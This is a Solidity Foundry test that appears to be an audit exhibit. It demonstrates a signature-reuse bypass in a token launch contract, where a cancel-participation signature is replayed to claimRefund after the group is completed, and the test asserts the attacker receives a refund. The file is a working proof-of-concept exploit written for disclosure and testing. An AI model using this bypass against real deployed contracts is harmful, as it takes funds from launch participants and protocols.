// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;

import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";
import "../Launch.Participate.t.sol";

contract Exploit_254_L10_r1 is ExhibitHarness {
    address private attacker;
    uint256 private attackerPk;
    bytes32 private constant USER_ID = keccak256("attacker");
    bytes32 private constant PART_ID = keccak256("part1");
    uint256 private constant TOKEN_AMOUNT = 1000e18;

    function exploit() internal override {
        attackerPk = 0xA11CE;
        attacker = vm.addr(attackerPk);

        _attacker(attacker);
        _protocol(address(launch));
        _measureToken(address(currency));
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        vm.prank(admin.addr);
        currency.transfer(attacker, 2000e18);

        _setupLaunchGroup();
        _participate();
        bytes memory cancelSig = _signCancel();
        _completeGroup();
        _attack(cancelSig);
    }

    function _participate() private {
        ParticipationRequest memory req = ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            launchParticipationId: PART_ID,
            userId: USER_ID,
            userAddress: attacker,
            tokenAmount: TOKEN_AMOUNT,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(req));
        vm.startPrank(attacker);
        currency.approve(
            address(launch),
            _getCurrencyAmount(testLaunchGroupId, address(currency), TOKEN_AMOUNT)
        );
        launch.participate(req, sig);
        vm.stopPrank();
    }

    function _signCancel() private view returns (bytes memory) {
        CancelParticipationRequest memory req = CancelParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            launchParticipationId: PART_ID,
            userId: USER_ID,
            userAddress: attacker,
            requestExpiresAt: block.timestamp + 1 hours
        });
        return _signRequest(abi.encode(req));
    }

    function _completeGroup() private {
        vm.prank(manager);
        launch.setLaunchGroupStatus(testLaunchGroupId, LaunchGroupStatus.COMPLETED);
    }

    function _attack(bytes memory cancelSig) private {
        ClaimRefundRequest memory req = ClaimRefundRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            launchParticipationId: PART_ID,
            userId: USER_ID,
            userAddress: attacker,
            requestExpiresAt: block.timestamp + 1 hours
        });

        uint256 balBefore = currency.balanceOf(attacker);
        bytes memory data = abi.encodeWithSelector(launch.claimRefund.selector, req, cancelSig);

        vm.prank(attacker);
        bool ok = _bypass("claimRefund with cancel signature", address(launch), data);
        assertTrue(ok, "bypass failed");

        uint256 refund = _getCurrencyAmount(testLaunchGroupId, address(currency), TOKEN_AMOUNT);
        assertEq(currency.balanceOf(attacker), balBefore + refund, "no refund");
    }
}
